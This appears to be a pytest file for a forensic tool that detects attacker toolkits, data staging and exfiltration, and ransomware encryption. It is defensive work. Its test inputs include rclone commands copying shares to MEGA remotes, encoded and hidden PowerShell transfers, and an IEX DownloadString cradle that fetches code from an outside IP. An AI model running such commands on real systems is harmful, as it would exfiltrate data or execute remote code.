"""v2.9: the attacker toolkit, staging and exfiltration, encryption on disk, and the work order.
Each rule is shown to fire, to hold back on the ordinary lookalike, and to say what it could not see."""

import base64
import json
import re
from pathlib import Path

import pytest

from afa.case_tools import case_host_ranking, case_ioc_sweep, case_tool_names
from afa.correlate import correlate_case, open_case, render_case_terminal
from afa.execution import SRUM_LIMITS
from afa.exfil import parse_transfer, staging_exfiltration
from afa.loader import Evidence
from afa.normalize import EVENT_KEYS
from afa.package import load_package
from afa.providers import CaseOfflinePlanner, OfflinePlanner
from afa.ransom import encryption_activity
from afa.rootcause import build_reconstruction, extract_iocs
from afa.tools import map_attack
from afa.toolkit import TOOLS, attacker_toolkit

CASE_DIR = "examples/sample-case"
EXFIL = {"T1560.001", "T1567.002"}



def run(cmd, proc="x.exe", ts="2026-05-02T10:00:00Z", user="svc", eid=4688):
    r = {k: "" for k in EVENT_KEYS}
    r.update(event_id=eid, ts=ts, channel="Security", process=proc, cmdline=cmd, user=user, detail=proc)
    return r


def techs(ev):
    return {t["id"] for t in map_attack(ev)["techniques"]}


def scan(**kw):
    return {"files": 1000, "folders": 50, "complete": True, "named": [], "archives": [], "appended_extensions": [],
            "repeated_files": [], **kw}


class TestToolkit:
    def test_the_collector_looks_for_the_same_files(self):
        text = Path("collector/Invoke-AfaCollect.ps1").read_text(encoding="utf-8")
        block = re.search(r"\$ToolNames = @\((.*?)\)", text, re.S).group(1)
        assert set(re.findall(r"'([^']+)'", block)) == {f for t in TOOLS for f in t["files"]}

    @pytest.mark.parametrize("name, tool", [("AdFind.exe", "AdFind"), ("advanced_ip_scanner_2.5.exe", "Advanced IP Scanner"),
                                            ("rclone.exe", "rclone"), ("MEGAsync.exe", "MEGAsync / MEGAcmd"),
                                            ("WinSCP.exe", "WinSCP"), ("7za.exe", "7-Zip"), ("Rar.exe", "WinRAR"),
                                            ("AnyDesk.exe", "AnyDesk"), ("PsExec64.exe", "PsExec")])
    def test_each_tool_present_then_run_and_never_a_technique(self, name, tool):
        path = f"C:\\Tools\\{name}"
        here = Evidence(file_scan=scan(named=[{"path": path, "name": name, "size": 5, "created": "2026-05-01T00:00:00Z",
                                               "sha1": "", "sha256": "AB" * 32}]))
        i = attacker_toolkit(here)["items"][0]
        assert i["tool"] == tool and i["state"] == "present" and i["sha256"] == "AB" * 32
        ran = Evidence(processes=[{"name": name, "path": path, "created": "2026-05-01T00:00:00Z", "cmdline": ""}])
        assert attacker_toolkit(ran)["items"][0]["state"] == "run"
        assert not techs(here) and "not a verdict" in attacker_toolkit(here)["dual_use"]

    def test_a_renamed_copy_is_recognized_and_a_namesake_is_not(self):
        ev = Evidence(sysmon=[{"event_id": 1, "ts": "2026-05-01T00:00:00Z", "image": "C:\\x\\svc.exe",
                               "original_file_name": "rclone.exe", "command_line": ""}])
        i = attacker_toolkit(ev)["items"][0]
        assert i["tool"] == "rclone" and "Sysmon records it as rclone.exe" in i["notes"][0]
        shape = Evidence(events=[run("c:\\x\\a.exe copy d:\\data store:in --transfers 8 --config c", "a.exe")])
        assert "form of rclone" in " ".join(attacker_toolkit(shape)["items"][0]["notes"])
        plain = Evidence(events=[run("robocopy copy d:\\data e:\\x", "robocopy.exe"), run("notepad rclone.txt", "notepad.exe")])
        assert attacker_toolkit(plain)["count"] == 0

    def test_a_run_belongs_to_the_file_that_ran(self):
        named = [{"path": "D:\\old\\rclone.exe", "name": "rclone.exe", "size": 1, "created": ""}]
        ev = Evidence(events=[run("C:\\tools\\rclone.exe version", "rclone.exe")], file_scan=scan(named=named))
        state = {i["path"].lower(): i["state"] for i in attacker_toolkit(ev)["items"]}
        assert state["d:\\old\\rclone.exe"] == "present" and state["c:\\tools\\rclone.exe"] == "run"

    @pytest.mark.parametrize("name, product", [("UnRAR.exe", "winrar"), ("7z2408-x64.exe", "7-zip"),
                                               ("RcloneBrowser.exe", "rclone browser"), ("WinSCP-6.3.5-Setup.exe", "winscp")])
    def test_a_file_still_named_after_its_product_is_not_renamed(self, name, product):
        ev = Evidence(amcache=[{"kind": "file", "name": name, "path": f"c:\\x\\{name}", "sha1": "", "recorded": "",
                                "publisher": "", "product": product, "signed": "", "key": "k"}])
        assert not any("renamed" in " ".join(i["notes"]) for i in attacker_toolkit(ev)["items"])

    def test_quiet_says_when_the_disk_was_not_scanned(self):
        assert "was not collected" in attacker_toolkit(Evidence())["note"]


class TestExfiltration:
    CMD = "C:\\Tools\\rclone.exe copy D:\\Finance store:in --transfers 8"

    def test_rclone_alone_is_a_lead(self):
        ev = Evidence(events=[run(self.CMD, "rclone.exe")])
        r = staging_exfiltration(ev)
        assert [i["level"] for i in r["items"]] == ["lead"] and "belongs to the customer" in r["leads"][0]["needs"][0]
        assert not techs(ev) & EXFIL

    MEGA = [{"tool": "rclone", "kind": "config", "path": "c", "remotes": [
        {"name": "store", "settings": {"type": "mega", "user": "x"}, "secrets_present": ["pass"]},
        {"name": "vault", "settings": {"type": "sftp", "host": "10.0.0.5"}, "secrets_present": []},
        {"name": "dmz", "settings": {"type": "sftp", "host": "203.0.113.9:22"}, "secrets_present": []}]}]
    PACK = "7z.exe a -pX -v1g c:\\t\\a.7z d:\\hr"

    def ev(self, *cmds, **kw):
        return Evidence(events=[c if isinstance(c, dict) else run(c) for c in cmds], transfer_tools=self.MEGA, **kw)

    def test_a_false_name_or_two_signs_make_a_finding(self):
        alias = self.ev("C:\\Tools\\svc.exe copy D:\\Finance store:in --transfers 8")
        assert "another name (svc.exe)" in staging_exfiltration(alias)["findings"][0]["caveat"] and "T1567.002" in techs(alias)
        open_folder = "C:\\ProgramData\\x\\rclone.exe copy D:\\Finance store:in"
        assert not staging_exfiltration(self.ev(open_folder))["findings"]                  # one sign: a lead
        pack = run(self.PACK, ts="2026-05-02T09:00:00Z")
        assert staging_exfiltration(self.ev(open_folder, pack))["findings"]

    @pytest.mark.parametrize("cmd", [
        '"C:\\Program Files\\rclone\\rclone.exe" copy D:\\bk store:co --transfers 8',
        'cmd.exe /c "C:\\Tools\\rclone.exe" copy D:\\bk store:co --transfers 8',
        'powershell -Command "rclone sync D:\\bk store:co --transfers 8"',
        "C:\\ProgramData\\chocolatey\\bin\\rclone.exe copy D:\\bk store:co"])
    def test_an_honest_rclone_is_never_called_renamed(self, cmd):
        r = staging_exfiltration(self.ev(cmd))
        assert len(r["leads"]) == 1 and not r["findings"] and "another name" not in r["leads"][0]["caveat"]

    def test_an_encoded_transfer_is_read_decoded(self):
        blob = base64.b64encode("rclone.exe copy C:\\d store:x".encode("utf-16-le")).decode()
        assert staging_exfiltration(self.ev(f"powershell -enc {blob}"))["leads"][0]["remote"] == "store"

    @pytest.mark.parametrize("cmd", ['"C:\\Program Files\\B\\rclone-amd64.exe" sync D:\\b store:bk --config c.conf',
                                     "powershell -File C:\\scripts\\backup.ps1 sync D:\\data store:bucket --config x.conf"])
    def test_a_versioned_name_or_a_script_is_not_a_false_name(self, cmd):
        assert [i["level"] for i in staging_exfiltration(self.ev(cmd))["items"]] == ["lead"]

    def test_two_remotes_of_one_name_are_told_apart_or_said_to_be_unclear(self):
        def cfg(path, kind, host=""):
            return {"tool": "rclone", "kind": "config", "path": path, "remotes": [
                {"name": "remote", "settings": {"type": kind, "host": host}, "secrets_present": []}]}
        tools = [cfg("c:\\a\\rclone.conf", "mega"), cfg("c:\\b\\rclone.conf", "sftp", "10.0.0.5")]
        plain = Evidence(events=[run("c:\\x\\a.exe copy d:\\f remote:in --transfers 8")], transfer_tools=tools)
        assert "several settings files" in staging_exfiltration(plain)["findings"][0]["statement"]
        named = Evidence(events=[run("c:\\x\\a.exe copy d:\\f remote:in --config c:\\a\\rclone.conf")], transfer_tools=tools)
        assert "MEGA" in staging_exfiltration(named)["findings"][0]["statement"]

    def test_a_server_by_bare_name_is_inside(self):
        tools = [{"tool": "rclone", "kind": "config", "path": "c", "remotes": [
            {"name": "nas", "settings": {"type": "sftp", "host": "nas01"}, "secrets_present": []}]}]
        ev = Evidence(events=[run("C:\\ProgramData\\J\\a.exe copy D:\\f nas:in --transfers 8")], transfer_tools=tools)
        assert not staging_exfiltration(ev)["findings"] and staging_exfiltration(ev)["leads"]

    def test_a_nightly_backup_is_two_leads(self):
        r = staging_exfiltration(self.ev(run(self.PACK, ts="2026-05-02T09:00:00Z"),
                                         "C:\\ProgramData\\chocolatey\\bin\\rclone.exe copy D:\\bk store:co"))
        assert len(r["leads"]) == 2 and not r["findings"]

    @pytest.mark.parametrize("cmd, want", [
        ("rclone copy -P C:\\Data store:x", ("c:\\data", "store")), ("rclone copy --transfers 10 C:\\Data store:x", ("c:\\data", "store")),
        ("cmd /c rclone move C:\\Data store:x", ("c:\\data", "store")),
        ("rclone copy C:\\Data :mega,user=a,pass=b:x", ("c:\\data", ":mega")),
        ("a.exe --config c.conf copy \\\\fs\\hr store:x", ("\\\\fs\\hr", "store")),
        ("powershell -c \"& C:\\Users\\Public\\svch.exe copy C:\\Shares mega:loot --transfers 8\"", ("c:\\shares", "mega")),
        ("powershell -w hidden -c rclone.exe copy C:\\d mega:x", ("c:\\d", "mega")),
        ('cmd /c "cd /d C:\\t && rclone.exe copy C:\\d mega:x"', ("c:\\d", "mega")),
        ('cmd /c start "job" /min rclone.exe copy C:\\d mega:x', ("c:\\d", "mega")),
        ("rclone copy --max-depth 2 C:\\d mega:x", ("c:\\d", "mega")), ("rclone --contimeout 60s copy C:\\d mega:x -P", ("c:\\d", "mega")),
        ("tar -cf a.tar x; echo copy a b:c", None), ("cmd /c", None), ("powershell -file", None),
        ("rclone copy store:x C:\\Data", None), ("rclone copy a:x b:y", None), ("rclone copy C:\\a D:\\b", None),
        ("s3cmd sync D:\\ s3://b --config=x", None), ("robocopy D:\\a E:\\b", None), ("git copy x y:z", None), ("", None)])
    def test_what_counts_as_a_copy_out(self, cmd, want):
        t = parse_transfer(cmd.lower())
        assert (t and (t["from"], t["remote"])) == want

    def test_archives_are_leads_until_something_left_soon_after(self):
        out = "C:\\Tools\\svc.exe copy D:\\Finance store:in --transfers 8"
        assert not staging_exfiltration(self.ev(self.PACK))["findings"]
        both = staging_exfiltration(self.ev(run(self.PACK, ts="2026-05-02T09:00:00Z"), out))
        assert {i["technique"] for i in both["findings"]} == EXFIL
        for ts in ("2026-05-02T12:00:00Z", "2025-05-02T09:00:00Z"):                       # after it, or a year before
            r = staging_exfiltration(self.ev(run(self.PACK, ts=ts), out))
            assert [i["kind"] for i in r["findings"]] == ["transfer"]

    def test_the_technique_follows_the_kind_of_remote(self):
        def got(remote):
            return staging_exfiltration(self.ev(f"C:\\x\\a.exe copy D:\\f {remote}:in --transfers 8"))
        assert got("dmz")["findings"][0]["technique"] == "T1048"
        assert got("nowhere")["findings"][0]["technique"] == "T1567"
        inside = got("vault")                                  # a server inside the network: a lead, never swept as an indicator
        assert not inside["findings"] and "internal network" in inside["leads"][0]["needs"][1]

    def test_srum_is_matched_by_path_not_by_name(self):
        def net(path, n):
            return {"kind": "network", "ts": "2026-05-02T10:00:00Z", "program": "svchost.exe", "path": path, "sid": "",
                    "account": "a", "bytes_sent": n, "bytes_received": 0}
        ev = self.ev("C:\\Temp\\svchost.exe copy D:\\f store:in --transfers 8",
                     srum=[net("\\Device\\HarddiskVolume2\\Windows\\System32\\svchost.exe", 900_000_000),
                           net("\\Device\\HarddiskVolume2\\Temp\\svchost.exe", 5)])
        assert [u["bytes_sent"] for u in staging_exfiltration(ev)["sent"]] == [5]

    @pytest.mark.parametrize("cmd", ["tar -xzf a.tgz", "7z x a.7z", "Compress-Archive -Path C:\\x -DestinationPath c:\\y.zip",
                                     "rclone.exe copy C:\\a D:\\b", "rclone.exe listremotes"])
    def test_ordinary_commands_are_never_findings(self, cmd):
        r = staging_exfiltration(Evidence(events=[run(cmd)]))
        assert not r["findings"] and not [i for i in r["items"] if i["kind"] == "transfer"]

    def test_srum_volume_alone_is_a_lead_and_never_proof(self):
        def ev(n):
            return Evidence(srum=[{"kind": "network", "ts": "2026-05-02T10:00:00Z", "program": "MEGAsync.exe", "path": "x",
                                   "sid": "", "account": "a", "bytes_sent": n, "bytes_received": 0}],
                            parsed_files={"srum": {"parsed": True, "network_table": True, "database_state": "clean shutdown"}})
        r = staging_exfiltration(ev(3 * 10**9))
        assert r["leads"][0]["kind"] == "volume" and r["leads"][0]["caveat"] == SRUM_LIMITS and not techs(ev(3 * 10**9)) & EXFIL
        assert staging_exfiltration(ev(5000))["count"] == 0

    def test_the_sample_ties_command_settings_and_numbers(self):
        ev, _ = load_package(f"{CASE_DIR}/db-02")
        r = staging_exfiltration(ev)
        t = next(i for i in r["findings"] if i["kind"] == "transfer")
        assert "203.0.113.77" in t["statement"] and "4,285,000,000 bytes sent by svcsync.exe" in t["support"][0]
        assert r["remotes"][0]["secrets_present"] == ["pass"] and r["archive_count"] == 3
        a = OfflinePlanner().investigate("Was data exfiltrated?", ev)
        assert "its value was not collected" in a.text and "not proof of what was taken" in a.text
        assert "203.0.113.77" in extract_iocs(ev)["external_ips"]

    def test_quiet_and_unread_are_different_answers(self):
        r = staging_exfiltration(Evidence())
        assert r["count"] == 0 and any("not collected" in x for x in r["limits"])


class TestEncryption:
    def ext(self, **kw):
        return {"extension": "zzz9", "count": 500, "folders": 40, "bytes": 1, "first_modified": "2026-05-02T03:10:20Z",
                "last_modified": "2026-05-02T03:14:40Z", "samples": ["D:\\a.docx.zzz9"],
                "minutes": [{"minute": f"2026-05-02T03:1{i}Z", "count": 100} for i in range(5)], **kw}

    NOTE = {"name": "HOW_TO_GET_BACK.txt", "size": 900, "folders": 40, "first_created": "2026-05-02T03:10:21Z",
            "last_created": "2026-05-02T03:14:41Z", "sample": "D:\\HOW_TO_GET_BACK.txt", "sha256": "", "text": "x"}

    def test_both_marks_together_are_a_finding_with_the_window(self):
        ev = Evidence(file_scan=scan(appended_extensions=[self.ext()], repeated_files=[self.NOTE]))
        i = encryption_activity(ev)["findings"][0]
        assert i["window"] == {"start": "2026-05-02T03:10:20Z", "end": "2026-05-02T03:14:40Z", "files": 500, "outside": 0}
        assert "T1486" in techs(ev) and "keep or change them" in i["caveat"]
        assert any(p["phase"] == "Impact" and p["ts"].startswith("2026-05-02T03:10") for p in build_reconstruction(ev)["chain"])

    def test_one_mark_alone_is_a_lead_or_nothing(self):
        ev = Evidence(file_scan=scan(appended_extensions=[self.ext()]))
        assert encryption_activity(ev)["leads"] and not encryption_activity(ev)["findings"] and "T1486" not in techs(ev)
        old = {**self.NOTE, "first_created": "2025-01-01T00:00:00Z"}      # a licence file that was always there
        assert not encryption_activity(Evidence(file_scan=scan(appended_extensions=[self.ext()], repeated_files=[old])))["findings"]
        assert encryption_activity(Evidence(file_scan=scan(repeated_files=[self.NOTE])))["count"] == 0
        for change in ({"name": "LICENSE.txt"}, {"name": "README.md"}):           # what a clone or a restore repeats
            ev = Evidence(file_scan=scan(appended_extensions=[self.ext()], repeated_files=[{**self.NOTE, **change}]))
            assert encryption_activity(ev)["leads"] and not encryption_activity(ev)["findings"]
        sparse = {**self.NOTE, "folders": 8}                              # beside a few of the folders only
        assert not encryption_activity(Evidence(file_scan=scan(appended_extensions=[self.ext()], repeated_files=[sparse])))["findings"]
        nightly = self.ext(minutes=[{"minute": f"2026-0{1 + i // 28}-{1 + i % 28:02d}T01:00Z", "count": 3} for i in range(150)])
        assert encryption_activity(Evidence(file_scan=scan(appended_extensions=[nightly], repeated_files=[self.NOTE])))["count"] == 0
        few = self.ext(count=20, folders=3)
        assert encryption_activity(Evidence(file_scan=scan(appended_extensions=[few], repeated_files=[self.NOTE])))["count"] == 0

    def test_the_window_is_the_busiest_run_and_strays_are_counted(self):
        e = self.ext(first_modified="2026-04-01T00:00:00Z",
                     minutes=[{"minute": "2026-04-01T00:00Z", "count": 3}, {"minute": "2026-05-02T03:10Z", "count": 497}])
        w = encryption_activity(Evidence(file_scan=scan(appended_extensions=[e])))["leads"][0]["window"]
        assert w["start"] == "2026-05-02T03:10:00Z" and w["files"] == 497 and w["outside"] == 3

    def test_an_unscanned_disk_is_not_a_clean_one(self):
        cov = {"sources": [{"source": "file scan", "location": "D:\\", "state": "partial", "detail": "the time budget ran out"}]}
        r = encryption_activity(Evidence(file_scan=scan(), coverage=cov))
        assert r["count"] == 0 and "time budget ran out" in r["limits"][0]
        assert "was not collected" in encryption_activity(Evidence())["limits"][0]

    def test_scan_times_follow_the_case_clock(self):
        from afa.clock import corrected_evidence
        ev = Evidence(file_scan=scan(appended_extensions=[self.ext()], repeated_files=[self.NOTE]))
        fixed = corrected_evidence(ev, {"measured": True, "applied_seconds": 3607})
        w = encryption_activity(fixed)["findings"][0]["window"]
        assert w["start"] == "2026-05-02T02:10:13Z" and w["end"] == "2026-05-02T02:14:33Z"
        assert ev.file_scan["repeated_files"][0]["first_created"] == self.NOTE["first_created"]   # the original is untouched


def test_script_blocks_are_read_whole_when_they_are_commands_not_libraries():
    from afa.tools import analyze_command_intent
    cradle = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a')"

    def hits(text):
        ev = Evidence(events=[{**run(text, eid=4104), "detail": "ScriptBlock: " + text[:400]}])
        return [i for i in analyze_command_intent(ev)["items"] if "download_cradle" in i["intent"]]
    assert hits("$a = 1\n" * 100 + cradle)                    # past the 400-character summary
    assert not hits("$a = 1\n" * 900 + cradle)                # library-sized: only its start is read


class TestWorkOrder:
    def test_the_sample_order_and_its_reasons(self):
        r = correlate_case(CASE_DIR)["host_ranking"]
        assert [(x["rank"], x["host"], x["place"]) for x in r["items"]] == [
            (1, "DC-01", "domain"), (2, "DB-02", "encryption"), (3, "WEB-01", "entry")]
        assert all(x["evidence"] for h in r["items"] for x in h["reasons"]) and r["items"][0]["unread"] == ["amcache: denied"]
        assert "not a score" in r["note"] and not re.search(r"\d+\s?%", json.dumps(r["items"]))

    def test_a_host_with_nothing_is_last_and_says_so(self, tmp_path):
        import hashlib
        import shutil
        shutil.copytree(CASE_DIR, tmp_path / "c")
        quiet = tmp_path / "c" / "app-09"
        quiet.mkdir()
        (quiet / "users.json").write_text("[]")
        (quiet / "manifest.json").write_text(json.dumps({"host": {"computer": "APP-09"}, "files": [{"name": "users.json", "sha256": hashlib.sha256(b"[]").hexdigest()}]}))
        last = correlate_case(tmp_path / "c")["host_ranking"]["items"][-1]
        assert last["host"] == "APP-09" and last["place"] == "nothing" and "in what was collected" in last["why"]

    def test_everywhere_it_is_shown(self):
        case = open_case(CASE_DIR)
        assert "case_host_ranking" in case_tool_names() and case_host_ranking(case)["count"] == 3
        a = CaseOfflinePlanner().investigate("Which host should we work on first?", case)
        assert [c.name for c in a.tool_calls] == ["case_host_ranking"] and a.text.startswith("1. DC-01")
        assert "Hosts by triage priority" in render_case_terminal(case.campaign)
        from afa.report import render_case_html
        assert "Hosts by triage priority" in render_case_html(case.campaign)

    def test_the_transfer_destination_is_swept_across_the_case(self):
        r = case_ioc_sweep(open_case(CASE_DIR), from_analysis=True)
        hit = next(i for i in r["results"] if i["value"] == "203.0.113.77")
        assert hit["host_count"] == 1


def test_the_console_page_has_what_it_shows():
    from starlette.testclient import TestClient
    from afa.gui import create_app
    c = TestClient(create_app({"packages": CASE_DIR}))
    b = c.get("/api/host/db-02").json()["back_half"]
    assert b["encryption"]["findings"] and b["exfil"]["findings"] and b["toolkit"]["items"]
    assert "<h1>Ransomware</h1>" in c.get("/").text
